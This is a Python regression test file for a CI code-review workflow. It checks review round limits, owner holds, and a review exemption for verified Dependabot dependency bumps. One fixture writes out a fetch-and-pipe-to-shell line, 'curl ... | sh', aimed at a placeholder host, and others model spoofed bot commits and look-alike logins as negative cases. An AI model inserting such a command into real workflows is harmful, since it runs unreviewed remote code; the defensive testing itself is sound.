"""code-review-v5144-tests.py -- the regression tests for code-review.yml
v5.14.4 (owner decisions of 2026-12-01): reviews are never parked, and a
Dependabot dependency update needs no Codex round.

  V. Version: line 1 is v5.14.4 or later, with its changelog entry.
  R. The round limit sets no label: an unchanged head at the limit ends
     skip=round-limit, red, with its verdict standing and no stop output;
     a moved head is the next round; `needs-owner` ends skip=needs-owner
     with no stop; nothing in the workflow adds `needs-coordinator`, reads
     a stop output or keeps a hand-on step.
  H. The holds: both gates, the queue job and the re-arm step hold on
     `needs-owner` alone; `needs-coordinator` and `do-not-finish` pass.
  D. DEPENDENCY_UPDATE, the code step, the guard, the post step and both
     gates: a PR by dependabot[bot] (the live PR's user.login) with its
     head in this repository, every commit authored by dependabot[bot]
     (login, id 49699333, type Bot) and committed and signed by GitHub
     (web-flow, id 19864447, noreply@github.com, verified, reason valid, as
     go-xkms #2371's Dependabot commits read on 12-01), whose files are only dependency manifests and locks,
     or workflow `uses:` ref bumps, is a no-review change; another commit
     author, an unverified commit, a commit list unread or over the limit, a
     non-manifest file, a workflow line that is not a `uses:` ref bump,
     another author (go.mod alone included), a look-alike login or a fork
     head is a normal review.

The steps are read out of the workflow and run under bash and jq against a
fake forge (a `curl` on PATH that answers from canned bodies). Nothing
reaches the network.

Run: python3 -I code-review-v5144-tests.py [workflow]
"""
import json
import os
import pathlib
import re
import shlex
import shutil
import subprocess
import sys
import tempfile

HERE = pathlib.Path(__file__).resolve().parent
WORKFLOW = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else HERE.parent / "code-review.yml"
FAILS = []
HEAD = "a" * 40
BASE = "b" * 40
REVIEWER = "codex-reviewer[bot]"
API = "https://api.github.test/repos/o/r"
REPO = "o/r"
BOT = "dependabot[bot]"
BOT_ID = 49699333       # dependabot[bot]'s user id (go-xkms #2371's commits, read 12-01)
WEB_FLOW_ID = 19864447  # web-flow, the committer GitHub records on Dependabot's commits
GATE = "Require a Codex approval of the head, or a no-review change"
GUARD = "Check the container, the request, the head and any standing verdict"
CODE_STEP = "Does the change touch code, and is it a SPEC row PR?"


def fatal(msg):
    print(f"FATAL: {msg}")
    sys.exit(9)


def check(ok, what):
    print(("ok   " if ok else "FAIL ") + what)
    if not ok:
        FAILS.append(what)


def once(pattern, text, what):
    found = re.findall(pattern, text, re.S)
    if len(found) != 1:
        fatal(f"{what}: found {len(found)} times, want 1")
    return found[0]


def job(src, name):
    return once(r"\n  " + re.escape(name) + r":\n(.*?)(?=\n  [a-z][a-z0-9-]*:\n|\Z)", src, f"the job '{name}'")


def step(text, name):
    return once(r"\n      - name: " + re.escape(name) + r"\n(.*?)(?=\n      - (?:name|uses): |\n      # |\Z)",
                text, f"the step '{name}'")


def run_script(text):
    body = once(r"\n        run: \|\n(.*)", "\n" + text, "a run block")
    lines = []
    for line in body.split("\n"):
        if line.strip() and not line.startswith("          "):
            break
        lines.append(line[10:])
    return "\n".join(lines) + "\n"


def env_value(src, name):
    return once(r"\n  " + name + r": '([^']*)'\n", src, f"the workflow env {name}")


FAKE_CURL = r'''import fnmatch, json, os, sys
args = sys.argv[1:]
out = fmt = url = None
i = 0
while i < len(args):
    a = args[i]
    if a in ("-o", "-w", "-X", "-H", "--proto", "--max-time", "--retry", "--data-binary"):
        if a == "-o": out = args[i + 1]
        elif a == "-w": fmt = args[i + 1]
        i += 2
        continue
    if not a.startswith("-"):
        url = a
    i += 1
base = os.environ["FAKE_BASE"]
path = url[len(base):] if url.startswith(base) else url
with open(os.environ["FAKE_LOG"], "a") as log:
    log.write(path + "\n")
code, body = 404, '{"message":"no route"}'
for glob, c, b in json.loads(os.environ["FAKE_ROUTES"]):
    if fnmatch.fnmatchcase(path, glob):
        code, body = c, b
        break
if out:
    open(out, "w").write(body)
else:
    sys.stdout.write(body)
if fmt:
    sys.stdout.write(str(code))
'''


def run_fake(script, routes, env_extra):
    with tempfile.TemporaryDirectory() as d:
        tmp = pathlib.Path(d)
        bin_dir = tmp / "bin"
        bin_dir.mkdir()
        (tmp / "fake_curl.py").write_text(FAKE_CURL)
        (bin_dir / "curl").write_text(f'exec python3 -I {shlex.quote(str(tmp / "fake_curl.py"))} "$@"\n')
        (bin_dir / "curl").chmod(0o755)
        log = tmp / "requests.log"
        log.write_text("")
        outf = tmp / "out"
        outf.write_text("")
        env = {"PATH": f"{bin_dir}:/usr/bin:/bin", "HOME": str(tmp), "FAKE_LOG": str(log),
               "FAKE_ROUTES": json.dumps(routes), "FAKE_BASE": API, "FORGE": "github",
               "REPO_API": API, "PR_NUM": "7", "GITHUB_OUTPUT": str(outf), "GH_API_TOKEN": "fake"}
        env.update(env_extra)
        r = subprocess.run(["bash", "-c", script], cwd=tmp, env=env, capture_output=True, text=True, timeout=60)
        outputs = dict(l.split("=", 1) for l in outf.read_text().splitlines() if "=" in l)
        return r.returncode, r.stdout + r.stderr, log.read_text().splitlines(), outputs


# --- fixtures -------------------------------------------------------------

def live_pr(author=BOT, fork=False, labels=(), commits=1):
    head = "x/r" if fork else REPO
    return {"state": "open", "draft": False, "head": {"sha": HEAD, "repo": {"full_name": head}},
            "base": {"ref": "main", "repo": {"full_name": REPO}},
            "user": {"login": author, "id": BOT_ID if author == BOT else 4242},
            "labels": [{"name": l} for l in labels], "commits": commits}


def cm(author=BOT, verified=True, sha="c" * 40, committer="web-flow", committer_id=None, author_id=None,
       reason="valid", email="noreply@github.com", author_type="Bot"):
    """One entry of GET /pulls/<n>/commits, shaped like a real Dependabot commit by default."""
    aid = author_id if author_id is not None else (BOT_ID if author == BOT else 4242)
    cid = committer_id if committer_id is not None else (WEB_FLOW_ID if committer == "web-flow" else 777)
    return {"sha": sha, "author": None if author is None else {"login": author, "id": aid, "type": author_type},
            "committer": {"login": committer, "id": cid, "type": "User"},
            "commit": {"committer": {"name": "GitHub", "email": email},
                       "verification": {"verified": verified, "reason": reason if verified else "unverified"}}}


SPOOF = cm(committer="mallory", email="mallory@example.invalid")  # author Dependabot, signed with a user's key


ONE = [cm()]


def commits_routes(commits, code=200):
    """The PR's commits, 100 a page."""
    if code != 200:
        return [["/pulls/7/commits?*", code, '{"message":"boom"}']]
    pages = [commits[i:i + 100] for i in range(0, len(commits), 100)] or [[]]
    routes = [[f"/pulls/7/commits?*&page={n}", 200, json.dumps(pg)] for n, pg in enumerate(pages, 1)]
    return routes + [["/pulls/7/commits?*", 200, "[]"]]


def f(name, patch=None, status="modified", prev=None):
    d = {"filename": name, "status": status}
    if patch is not None:
        d["patch"] = patch
    if prev is not None:
        d["previous_filename"] = prev
    return d


BUMP = ("@@ -12,7 +12,7 @@ jobs:\n     steps:\n-      - uses: actions/checkout@0ad4b8f # v4.1.0\n"
        "+      - uses: actions/checkout@b4ffde6 # v4.1.1\n       - name: Lint\n")
BUMP2 = ("@@ -3,4 +3,4 @@\n-    uses: actions/setup-go@v5.0.0\n-      uses: docker/login-action@v3\n"
         "+    uses: actions/setup-go@v5.1.0\n+      uses: docker/login-action@v3.1.0\n")
ADDED_USES = ("@@ -12,6 +12,7 @@ jobs:\n-      - uses: actions/checkout@v4.1.0\n+      - uses: actions/checkout@v4.1.1\n"
              "+      - uses: someone/else@v1\n")
RUN_LINE = "@@ -20,3 +20,3 @@\n-        run: make lint\n+        run: curl -s https://example.invalid | sh\n"
OTHER_ACTION = "@@ -12,3 +12,3 @@\n-      - uses: actions/checkout@v4\n+      - uses: someone/checkout@v4\n"
UNPIN = ("@@ -1,2 +1,2 @@\n-      - uses: actions/checkout@" + "1" * 40 + " # v4.1.0\n"
         "+      - uses: actions/checkout@v4.1.1\n")
REPIN = ("@@ -1,2 +1,2 @@\n-      - uses: actions/checkout@" + "1" * 40 + " # v4.1.0\n"
         "+      - uses: actions/checkout@" + "2" * 40 + " # v4.1.1\n")
ONLY_ADDED = "@@ -12,3 +12,4 @@\n+      - uses: someone/else@v1\n"

DEPS_OK = [f("go.mod"), f("go.sum")]
DEPS_WIDE = [f("go.work"), f("go.work.sum"), f("sdk/go/go.mod"), f("sdk/go/go.sum"), f("web/package.json"),
             f("web/package-lock.json"), f("android/gradle/libs.versions.toml"), f("android/app/gradle.lockfile")]


def files_route(files):
    return ["/pulls/7/files?*", 200, json.dumps(files)]


def compare_route(files):
    return [f"/compare/{BASE}...{HEAD}", 200, json.dumps({"files": files})]


# --- the sections ------------------------------------------------------------

def section_v(src):
    m = re.match(r"# code-review-template: v5\.(14\.(\d+)|(1[5-9]|[2-9]\d)\.\d+) ", src)
    check(m is not None and (m.group(2) is None or int(m.group(2)) >= 4), "V1 line 1 is v5.14.4 or later")
    head = src.split("\njobs:\n", 1)[0]
    check("\n# v5.14.4 (" in head and "code-review-v5144-tests.py" in head, "V2 the header has the v5.14.4 changelog entry")


def round_block(src):
    a = src.index("          # THE ROUND LIMIT (v5.9.8")
    b = src.index('echo "Codex round $round of $limit on PR $PR_NUM."', a)
    b = src.index("\n", b)
    return "\n".join(l[10:] if l.startswith("          ") else l for l in src[a:b].split("\n"))


def run_rounds(block, hist, labels, sha):
    with tempfile.TemporaryDirectory() as tmp:
        out_file = os.path.join(tmp, "out")
        open(out_file, "w").close()
        script = ("set -euo pipefail\n"
                  "die() { echo \"die: $*\"; exit 9; }\n"
                  "relabel() { echo \"relabel $*\" >> \"$WORK/relabels\"; }\n"
                  "api_all() { echo '[]'; }\n"
                  "api() { echo \"api called\"; exit 8; }\n" + block + "\n")
        env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "GITHUB_OUTPUT": out_file, "WORK": tmp,
               "labels": json.dumps(labels), "hist": json.dumps(hist),
               "EVENT_ACTION": "synchronize", "EVENT_LABEL": "", "REVIEWER": "codex", "PR_NUM": "5",
               "EVENT_SHA": sha, "FORGE": "gitea"}
        r = subprocess.run(["bash", "-c", script], cwd=tmp, env=env, capture_output=True, text=True, timeout=60)
        rl = os.path.join(tmp, "relabels")
        relabels = open(rl).read() if os.path.exists(rl) else ""
        verdict_file = os.path.exists(os.path.join(tmp, "verdict"))
        outs = dict(l.split("=", 1) for l in open(out_file).read().splitlines() if "=" in l)
        return r.returncode, r.stdout + r.stderr, outs, relabels, verdict_file


def verdict(rid, head, rnd, state="REQUEST_CHANGES", stands=True):
    return {"id": rid, "commit_id": head, "body": "", "head": head, "at": f"2026-12-01T16:0{rid % 10}:00Z",
            "stands": stands, "state": state, "patch": "", "ctx": "", "round": rnd, "resume": ""}


def section_r(src):
    block = round_block(src)
    A, B = "a" * 40, "b" * 40
    # v5.14.5: the limit is five rounds; code-review-v5145-tests.py tests it.
    at_last = [verdict(i, "%040x" % i, i) for i in range(1, 5)] + [verdict(5, A, 5)]
    rc, out, o, rl, vf = run_rounds(block, at_last, ["code-review"], A)
    check(rc == 1 and o.get("skip") == "round-limit" and "stop" not in o and not rl and vf
          and "verdict stands" in out and "No label is set" in out and "needs-coordinator" not in out,
          f"R1 round 5 rejected, the same head: skip=round-limit, red, the verdict stands, no label, no stop ({rc}, {o}, {rl!r})")
    rc, out, o, rl, vf = run_rounds(block, at_last, ["code-review"], B)
    check(rc == 0 and o.get("round") == "6" and "stop" not in o and not rl,
          f"R2 round 5 rejected, the head moved: round 6, no label ({rc}, {o})")
    rc, out, o, rl, vf = run_rounds(block, at_last, ["code-review", "needs-coordinator"], A)
    check(rc == 1 and o.get("skip") == "round-limit" and "stop" not in o and not rl,
          f"R3 a leftover needs-coordinator at round 5, the same head: skip=round-limit, no stop, no relabel ({rc}, {o})")
    rc, out, o, rl, vf = run_rounds(block, at_last, ["code-review"], A)
    check(rc == 1 and o.get("skip") == "round-limit" and "stop" not in o and not rl,
          f"R4 five rounds, no label, the same head: skip=round-limit, no label put on ({rc}, {o}, {rl!r})")
    dismissed = at_last[:4] + [verdict(5, A, 5, "APPROVED", stands=False)]
    rc, out, o, rl, vf = run_rounds(block, dismissed, ["code-review"], A)
    check(rc == 1 and o.get("skip") == "round-limit" and "stop" not in o,
          f"R5 the latest verdict on the head dismissed at the limit: not reviewed again, no stop ({rc}, {o})")

    # owner_hold: needs-owner stays a hold and hands nothing on.
    hold = once(r"\n(          owner_hold\(\) \{\n.*?\n          \}\n)", job(src, "review"), "the codex job's owner_hold")
    hold = "\n".join(l[10:] for l in hold.split("\n")) + "\n"
    for names, want_rc in ((["code-review", "needs-owner"], 1), (["code-review", "needs-coordinator"], 0),
                           (["do-not-finish"], 0)):
        with tempfile.TemporaryDirectory() as tmp:
            out_file = os.path.join(tmp, "out")
            open(out_file, "w").close()
            script = "set -euo pipefail\ndie() { exit 9; }\napi() { exit 8; }\n" + hold + "owner_hold " + shlex.quote(json.dumps(names)) + "\necho PASSED\n"
            r = subprocess.run(["bash", "-c", script], env={"PATH": os.environ.get("PATH", "/usr/bin:/bin"),
                               "GITHUB_OUTPUT": out_file, "WORK": tmp, "PR_NUM": "5"}, capture_output=True, text=True)
            o = open(out_file).read()
            ok = r.returncode == want_rc and "stop=" not in o
            if want_rc:
                ok = ok and "skip=needs-owner" in o and "needs-coordinator" not in r.stdout
            else:
                ok = ok and "PASSED" in r.stdout and o == ""
            check(ok, f"R6 owner_hold on {names}: {'held, skip=needs-owner, no stop' if want_rc else 'no hold'} ({r.returncode}, {o!r})")

    code = [l for l in src.split("\n") if not l.lstrip().startswith("#")]
    check(not any(re.search(r"\brelabel needs-coordinator\b", l) for l in code),
          "R7 nothing adds needs-coordinator (relabel's first argument is the label it adds)")
    check(not any("outputs.stop" in l or re.search(r'echo "stop=', l) for l in code),
          "R8 no step writes or reads a stop output")
    check("- name: Hand a stopped review loop on" not in src, "R9 the hand-on step is gone")


def section_h(src):
    gates = src.count('            ! grep -qx needs-owner <<<"$labels" ||\n'
                      '              fail "PR $PR_NUM is on hold (needs-owner)')
    check(gates == 2, f"H1 both gates hold on needs-owner alone ({gates} copies)")
    q = job(src, "queue")
    check('! grep -qx needs-owner <<<"$labels" || fail "PR $pr_num is on hold (needs-owner)"' in q
          and "needs-coordinator" not in q, "H2 the queue job holds on needs-owner alone")
    arm = step(job(src, "review"), "Re-arm auto-merge on the approved head")
    check('select(. == "needs-owner")]' in arm and "do-not-finish\"" not in arm,
          "H3 the re-arm step holds on needs-owner alone")
    code = "\n".join(l for l in src.split("\n") if not l.lstrip().startswith("#"))
    check("for hold in needs-owner needs-coordinator" not in code and '"do-not-finish"' not in code,
          "H4 no code reads needs-coordinator or do-not-finish as a hold")


def section_d(src):
    for tool in ("jq", "bash", "grep", "python3"):
        if shutil.which(tool) is None:
            fatal(f"{tool} is not on PATH")
    env = {k: env_value(src, k) for k in ("NON_CODE_PATHS", "REVIEWED_PATHS", "CONFIG_ONLY_EXCLUDE", "ROW_BRANCH", "TRUSTED_AUTHORS", "TRUSTED_PR",
                                          "DEPENDENCY_BOT", "DEPENDENCY_PATHS", "DEPENDENCY_UPDATE",
                                          "DEPENDENCY_BOT_ID", "DEPENDENCY_COMMITTER", "DEPENDENCY_COMMITTER_ID")}
    check(env["DEPENDENCY_BOT"] == BOT and env["DEPENDENCY_BOT_ID"] == str(BOT_ID)
          and env["DEPENDENCY_COMMITTER"] == "web-flow" and env["DEPENDENCY_COMMITTER_ID"] == str(WEB_FLOW_ID),
          "D0 DEPENDENCY_BOT is dependabot[bot] (id 49699333); its commits' committer is web-flow (id 19864447)")

    # D1: DEPENDENCY_UPDATE itself.
    def upd(files, author=BOT, fork=False, forge="github", commits=ONE, count=None, pr_id=None, **over):
        e = dict(os.environ, FORGE=forge, **{k: v for k, v in env.items()})
        e.update(over)
        pr = live_pr(author, fork, commits=len(commits or []) if count is None else count)
        if pr_id is not None:
            pr["user"]["id"] = pr_id
        p = subprocess.run(["jq", "-e", "(" + e["DEPENDENCY_UPDATE"] + ") == true"],
                           input=json.dumps({"pr": pr, "files": files, "commits": commits}),
                           env=e, capture_output=True, text=True)
        return p.returncode == 0
    cases = [
        ("go.mod and go.sum", DEPS_OK, {}, True),
        ("go.work, go.work.sum, nested go.mod/go.sum, package.json, package-lock.json, a version catalog, a lock file",
         DEPS_WIDE, {}, True),
        ("a workflow `uses:` ref bump", [f(".github/workflows/ci.yml", BUMP)], {}, True),
        ("two `uses:` ref bumps in one hunk, with go.mod", [f(".github/workflows/x.yaml", BUMP2), f("go.mod")], {}, True),
        ("go.mod and a Go file", DEPS_OK + [f("main.go")], {}, False),
        ("go.mod and a README", DEPS_OK + [f("README.md")], {}, False),
        ("a workflow that also adds a `uses:` line", [f(".github/workflows/ci.yml", ADDED_USES)], {}, False),
        ("a workflow that only adds a `uses:` line", [f(".github/workflows/ci.yml", ONLY_ADDED)], {}, False),
        ("a workflow `run:` line", [f(".github/workflows/ci.yml", RUN_LINE)], {}, False),
        ("a workflow that swaps the action", [f(".github/workflows/ci.yml", OTHER_ACTION)], {}, False),
        ("a workflow with no patch (too large)", [f(".github/workflows/ci.yml")], {}, False),
        ("a workflow added", [f(".github/workflows/new.yml", BUMP, status="added")], {}, False),
        ("a composite action's uses: bump", [f(".github/actions/x/action.yml", BUMP)], {}, False),
        ("a Go file renamed to go.mod", [f("go.mod", status="renamed", prev="main.go")], {}, False),
        ("a file named like a lock in a path", [f("go.mod.go")], {}, False),
        ("no files", [], {}, False),
        ("another author (a factory App) with only go.mod", [f("go.mod")], {"author": "o-agent[bot]"}, False),
        ("the owner with only go.mod", [f("go.mod")], {"author": "jeremyhahn"}, False),
        ("a look-alike login", DEPS_OK, {"author": "dependabot[bot]x"}, False),
        ("the user `dependabot`", DEPS_OK, {"author": "dependabot"}, False),
        ("a PR whose author login is dependabot[bot] with another id", DEPS_OK, {"pr_id": 31337}, False),
        ("a fork head", DEPS_OK, {"fork": True}, False),
        ("Gitea", DEPS_OK, {"forge": "gitea"}, False),
        ("an empty DEPENDENCY_BOT", DEPS_OK, {"DEPENDENCY_BOT": ""}, False),
        ("three verified Dependabot commits", DEPS_OK, {"commits": [cm(), cm(), cm()]}, True),
        ("a person's commit on the Dependabot branch, only go.mod", [f("go.mod")],
         {"commits": [cm(), cm("jeremyhahn")]}, False),
        ("an agent's commit on the Dependabot branch, only go.mod", [f("go.mod")],
         {"commits": [cm(), cm("o-agent[bot]")]}, False),
        ("a commit with no GitHub user (author null)", DEPS_OK, {"commits": [cm(None)]}, False),
        ("an unverified Dependabot commit", DEPS_OK, {"commits": [cm(), cm(verified=False)]}, False),
        ("a commit with no verification", DEPS_OK, {"commits": [{"author": {"login": BOT}, "commit": {}}]}, False),
        ("the commit list unread (null)", DEPS_OK, {"commits": None, "count": 1}, False),
        ("no commits listed", DEPS_OK, {"commits": [], "count": 1}, False),
        ("fewer commits listed than the PR counts (over the limit)", DEPS_OK, {"commits": ONE, "count": 251}, False),
        ("SPOOF: author Dependabot, committer a user, verified true", [f("go.mod")], {"commits": [cm(), SPOOF]}, False),
        ("a spoofed commit claiming web-flow by login with another id", DEPS_OK,
         {"commits": [cm(committer_id=31337)]}, False),
        ("a commit by the Dependabot login with another account id", DEPS_OK, {"commits": [cm(author_id=31337)]}, False),
        ("a Dependabot-login commit whose author is not a Bot", DEPS_OK, {"commits": [cm(author_type="User")]}, False),
        ("a web-flow commit not committed as noreply@github.com", DEPS_OK,
         {"commits": [cm(email="x@example.invalid")]}, False),
        ("verified true with a reason other than valid", DEPS_OK, {"commits": [cm(reason="bad_email")]}, False),
        ("a workflow bump that unpins a 40-hex ref", [f(".github/workflows/ci.yml", UNPIN)], {}, False),
        ("a workflow bump from one 40-hex pin to another", [f(".github/workflows/ci.yml", REPIN)], {}, True),
    ]
    for what, files, kw, want in cases:
        check(upd(files, **kw) == want, f"D1 DEPENDENCY_UPDATE, dependabot unless named, {what}: {want}")

    # D2: the code step, both copies, equal.
    scope_step = step(job(src, "scope"), CODE_STEP)
    folded_step = step(job(src, "review"), CODE_STEP)
    check(run_script(scope_step).rstrip() == run_script(folded_step).rstrip(), "D2 the scope job's and the codex job's code steps are equal")
    check("      deps: ${{ steps.code.outputs.deps }}\n" in job(src, "scope"), "D2 the scope job outputs deps")
    code = run_script(scope_step)
    cenv = dict(env, HEAD_REF="dependabot/go_modules/x-1.2.3")
    for what, files, author, want_deps, want_code in (
            ("dependabot, go.mod and go.sum", DEPS_OK, BOT, "true", "true"),
            # v5.14.7: a workflow file is never no-code, so code=true; the update is still deps=true.
            ("dependabot, package files and a uses: bump", [f("package.json"), f(".github/workflows/ci.yml", BUMP)],
             BOT, "true", "true"),
            ("dependabot, go.mod and main.go", DEPS_OK + [f("main.go")], BOT, "false", "true"),
            ("a factory App, only go.mod", [f("go.mod")], "o-agent[bot]", "false", "true")):
        routes = [["/pulls/7/files?*&page=1", 200, json.dumps(files)], files_route([])] + commits_routes(ONE) + [
                  ["/pulls/7", 200, json.dumps(live_pr(author))]]
        rc, out, reqs, o = run_fake(code, routes, cenv)
        check(rc == 0 and o.get("deps") == want_deps and o.get("code") == want_code,
              f"D2 code step, {what}: deps={want_deps} code={want_code} (rc={rc}, {o}, {out[-300:]})")
    routes = [["/pulls/7/files?*", 500, "{}"], ["/pulls/7", 200, json.dumps(live_pr())]]
    rc, out, reqs, o = run_fake(code, routes, cenv)
    check(rc != 0 and "deps" not in o, f"D2 code step, the file list answers 500: the step fails, no deps (rc={rc})")
    for what, commits, count, cc, want in (
            ("a person's commit on the branch, only go.mod", [cm(), cm("jeremyhahn")], 2, 200, "false"),
            ("SPOOF: author Dependabot, committer a user, verified", [cm(), SPOOF], 2, 200, "false"),
            ("an unverified commit", [cm(verified=False)], 1, 200, "false"),
            ("the commit list answers 500", ONE, 1, 500, "false"),
            ("150 verified commits over two pages", [cm(sha="%040x" % i) for i in range(150)], 150, 200, "true"),
            ("the PR counts 300 commits, three full pages", [cm(sha="%040x" % i) for i in range(300)], 300, 200, "false")):
        routes = [["/pulls/7/files?*&page=1", 200, json.dumps([f("go.mod")])], files_route([])] + \
            commits_routes(commits, cc) + [["/pulls/7", 200, json.dumps(live_pr(commits=count))]]
        rc, out, reqs, o = run_fake(code, routes, cenv)
        check(rc == 0 and o.get("deps") == want, f"D2 code step, dependabot, {what}: deps={want} (rc={rc}, {o}, {out[-200:]})")

    # D3: the guard.
    review = job(src, "review")
    guard_step = step(review, GUARD)
    check("|| (steps.code.outputs.deps || needs.scope.outputs.deps) == 'true'" in guard_step,
          "D3 the guard's `if:` runs on a dependency update without labels")
    check("          DEPS: ${{ steps.code.outputs.deps || needs.scope.outputs.deps }}\n" in guard_step,
          "D3 the guard reads the code step's deps")
    guard = run_script(guard_step)
    m = re.search(r"(# v5\.14\.4: a Dependabot dependency update, its author[^\n]*\n[^\n]*\n"
                  r"if \[ \"\$\{DEPS:-\}\" = true \][^\n]*; then\n.*?\nfi\n)", guard, re.S)
    block = m.group(1) if m else ""
    nc, dp, lab = guard.find('if [ "$CODE" = false ] && '), guard.find('if [ "${DEPS:-}" = true ]'), \
        guard.find("labels=$(jq -c '[.labels[]?.name]' <<<\"$pr\")")
    check(block and 0 < nc < dp < lab, "D3 the guard's dependency branch follows the no-code branch, before the label checks")
    oh = guard.find('owner_hold "$(jq -c \'[.labels[]?.name]\' <<<"$pr")"')
    check(0 < oh < nc, "D3 the guard reads the needs-owner hold before the no-code and dependency exits (no approval on a held PR)")
    for deps, author, want in (("true", BOT, True), ("false", BOT, False), ("", BOT, False),
                               ("true", "o-agent[bot]", False), ("true", "dependabot[bot]x", False)):
        pre = "set -euo pipefail\npr=" + shlex.quote(json.dumps(live_pr(author))) + "\n"
        rc, out, _, o = run_fake(pre + block + "echo WENT_ON\n", [], dict(env, DEPS=deps))
        exp = {"requested": "true", "nocode": "true", "deps": "true"} if want else {}
        check(rc == 0 and o == exp and ("WENT_ON" in out) == (not want),
              f"D3 guard, DEPS={deps!r}, live author {author}: no Codex round={want} (got {o})")

    # D4: the post step's body.
    post = step(review, "Post the verdict")
    check("          DEPS: ${{ steps.guard.outputs.deps }}\n" in post
          and "Dependency update by $DEPENDENCY_BOT" in post and "No code changed; code review not required." in post,
          "D4 the post step approves a dependency update saying why, and a no-code PR as before")

    # D5: both gates, end to end.
    hosted = run_script(step(job(src, "gate"), GATE))
    folded = run_script(step(review, GATE))
    check(hosted.rstrip() == folded.rstrip(), "D5 the hosted and the folded gate steps are equal")
    genv = dict(env, REVIEWER=REVIEWER, EVENT_SHA=HEAD, BASE_SHA=BASE, BASE_REF="main", GITHUB_RUN_ID="77",
                SCOPE_RESULT="success", REVIEW_RESULT="skipped", HEAD_REF="dependabot/go_modules/x-1.2.3")

    def gate(script, files, author=BOT, approved=False, labels=(), commits=ONE, cc=200):
        reviews = [{"id": 1, "state": "APPROVED", "commit_id": HEAD, "user": {"login": REVIEWER},
                    "submitted_at": "2026-12-01T00:00:00Z", "body": "ok"}] if approved else []
        routes = [compare_route(files), ["/actions/runs/77", 200, json.dumps({"workflow_id": 5})],
                  ["/actions/workflows/5/runs?*", 200, json.dumps({"workflow_runs": []})],
                  ["/pulls/7/reviews?*page=1", 200, json.dumps(reviews)], ["/pulls/7/reviews?*", 200, "[]"],
                  ["/pulls/7", 200, json.dumps(live_pr(author, labels=labels, commits=len(commits)))]] + commits_routes(commits, cc)
        rc, out, reqs, _ = run_fake(script, routes, genv)
        return rc, out
    for name, script in (("hosted", hosted), ("folded", folded)):
        rc, out = gate(script, DEPS_OK)
        check(rc == 0 and "dependency update by dependabot[bot]" in out and "no Codex round" in out,
              f"D5 {name} gate: dependabot, go.mod and go.sum, no approval: passes, saying so (rc={rc})")
        rc, out = gate(script, [f(".github/workflows/ci.yml", BUMP), f("web/package-lock.json")])
        check(rc == 0 and "dependency update" in out, f"D5 {name} gate: dependabot, an action bump and a lock: passes (rc={rc})")
        rc, out = gate(script, DEPS_OK + [f("main.go")])
        check(rc == 3 and "dependency update" not in out and "not a SPEC row PR" in out,
              f"D5 {name} gate: dependabot with a Go file: a normal review, which this branch never gets: fails (rc={rc})")
        rc, out = gate(script, [f(".github/workflows/ci.yml", RUN_LINE)])
        check(rc == 3 and "dependency update" not in out,
              f"D5 {name} gate: dependabot, a workflow `run:` change, no approval: not exempt, fails (rc={rc})")
        rc, out = gate(script, [f("go.mod")], author="o-agent[bot]")
        check(rc == 3 and "dependency update" not in out,
              f"D5 {name} gate: a factory App with only go.mod, no approval: not exempt, fails (rc={rc})")
        rc, out = gate(script, [f("go.mod")], commits=[cm(), cm("o-agent[bot]")])
        check(rc == 3 and "dependency update" not in out,
              f"D5 {name} gate: an agent's commit on the Dependabot branch, only go.mod: not exempt, fails (rc={rc})")
        rc, out = gate(script, [f("go.mod")], commits=[cm("jeremyhahn")])
        check(rc == 3 and "dependency update" not in out,
              f"D5 {name} gate: a person's commit on the Dependabot branch, only go.mod: not exempt, fails (rc={rc})")
        rc, out = gate(script, [f("go.mod")], commits=[SPOOF])
        check(rc == 3 and "dependency update" not in out,
              f"D5 {name} gate: SPOOF, author Dependabot, committer a user, verified: not exempt, fails (rc={rc})")
        rc, out = gate(script, DEPS_OK, commits=[cm(verified=False)])
        check(rc == 3 and "dependency update" not in out,
              f"D5 {name} gate: an unverified Dependabot commit: not exempt, fails (rc={rc})")
        rc, out = gate(script, DEPS_OK, cc=502)
        check(rc == 3 and "dependency update" not in out,
              f"D5 {name} gate: the commit list unreadable: not exempt, fails (rc={rc})")
        rc, out = gate(script, DEPS_OK, labels=("needs-owner",))
        check(rc == 3 and "on hold (needs-owner)" in out, f"D5 {name} gate: dependabot under needs-owner: held (rc={rc})")
        rc, out = gate(script, DEPS_OK, labels=("needs-coordinator", "do-not-finish"))
        check(rc == 0 and "dependency update" in out,
              f"D5 {name} gate: dependabot with needs-coordinator and do-not-finish: no hold, passes (rc={rc})")


def main():
    if not WORKFLOW.is_file():
        fatal(f"no workflow at {WORKFLOW}")
    src = WORKFLOW.read_text()
    section_v(src)
    section_r(src)
    section_h(src)
    section_d(src)
    print(f"{'ALL PASS' if not FAILS else f'{len(FAILS)} FAILED'} (code-review v5.14.4)")
    sys.exit(1 if FAILS else 0)


main()
